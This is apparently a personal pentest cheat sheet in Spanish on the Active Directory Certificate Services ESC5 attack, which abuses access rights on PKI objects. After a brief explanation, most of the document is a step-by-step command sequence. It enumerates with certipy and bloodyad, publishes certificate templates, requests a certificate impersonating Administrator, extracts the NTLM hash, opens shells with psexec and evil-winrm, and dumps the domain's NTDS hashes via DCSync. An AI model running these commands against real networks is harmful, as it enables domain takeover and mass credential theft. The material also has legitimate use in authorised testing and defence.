# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC5 

# ESC5 - Vulnerable PKI Object Access Control

## ¿Por qué funciona?

* AD CS depende de **otros objetos en AD** además de los templates → la CA, su cuenta de equipo, contenedores de PKI, NTAuth
* Si tenemos control sobre alguno, podemos **comprometer la CA** o **alterar la confianza** del dominio
* Comprometer la cuenta de equipo de la CA (RBCD, Shadow Credentials) → admin en el servidor de la CA → robar la **llave privada** de la CA
* Con la llave privada de la CA → forjar certificados para **cualquier usuario** (Golden Certificate)

! No es un template vulnerable, es un **ACL abuse** sobre la infraestructura PKI → enumerarlo con BloodHound
! Golden Certificate persiste aunque se cambien todas las contraseñas del dominio

---

El usuario tiene permisos peligrosos sobre objetos de la infraestructura PKI (distintos a los templates). Esto permite comprometer el servidor de la CA o modificar la configuración de confianza del dominio.

Objetos a revisar (control sobre cualquiera):
* **Cuenta de equipo de la CA** → `CN=<CA_SERVER>,CN=Computers,...` → RBCD / Shadow Credentials
* **Objeto de la CA** → `CN=<CA Name>,CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,...`
* **Contenedor Certificate Templates** → crear templates nuevos
* **NTAuthCertificates** → agregar una CA propia como confiable
* **Contenedor Public Key Services / AIA / CDP**

Permisos peligrosos:
* **FullControl**, **WriteOwner**, **WriteDacl**, **WriteProperty**, **GenericWrite**

## Enumeración General 

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u 'user' -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)
	- Enabled = FALSE   # Quiere decir que la plantilla no esta publicada 
	- Enrollee Supplies Subject = TRUE   # Quiere decir que vulnerable a ESC1
```

## ESC 5: Forma 1

```bash 
Paso 1:
# Se buscan los permisos 
❯ bloodyad --host IP_DC -d enterprise.com -u user -p 'P@$$w0rd123!' get object "CN=Public Key Services,CN=Services,CN=Configuration,DC=enterprise,DC=com" --attr nTSecurityDescriptor --resolve-sd

	# Se busca el permiso de 'GenericAll'

❯ bloodyad --host IP_DC -d enterprise.com -u user -p 'P@$$w0rd123!' get object "CN=192.168.5.100,CN=Public Key Services,CN=Services,CN=Configuration,DC=enterprise,DC=com" --attr nTSecurityDescriptor --resolve-sd

# Muestra las plantillas habilitadas 
❯ bloodyad --host IP_DC -d enterprise.com -u user -p 'P@$$w0rd123!' get object "CN=192.168.5.100,CN=Public Key Services,CN=Services,CN=Configuration,DC=enterprise,DC=com" --attr certificateTemplates
```

```bash 
Paso 2:
# Publicar todas la plantillas 
❯ bloodyad --host IP_DC -d enterprise.com -u user -p 'P@$$w0rd123!' set object "CN=192.168.5.100,CN=Public Key Services,CN=Services,CN=Configuration,DC=enterprise,DC=com" certificateTemplates -v <Template>
```

```bash 
Paso 3:
# Solicitar un certificado como Administrador 
❯ certipy-ad req -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -ca 'CA' -template '<Template>' -upn 'Administrator@domain.local' -target IP_DC 

	# ca = Certificate Authority (CA), se obtiene del comando 'find' 
	# template = Nombre de la plantilla vulnerable 
	# upn = Es la identidad que quieres que represente el certificado (Administrator)

NOTA:
	- Se obtiene un archivo llamado 'administrator.pfx'

Paso 4:
# Autenticarse usando el certificado obtenido un TGT para obtener el HASH NTLM
❯ certipy-ad auth -pfx administrator.pfx -dc-ip IP_DC

Paso 5:
# Conectarse al server como Administrator 
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff

# DCSync 
❯ nxc smb IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff --ntds 


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 
```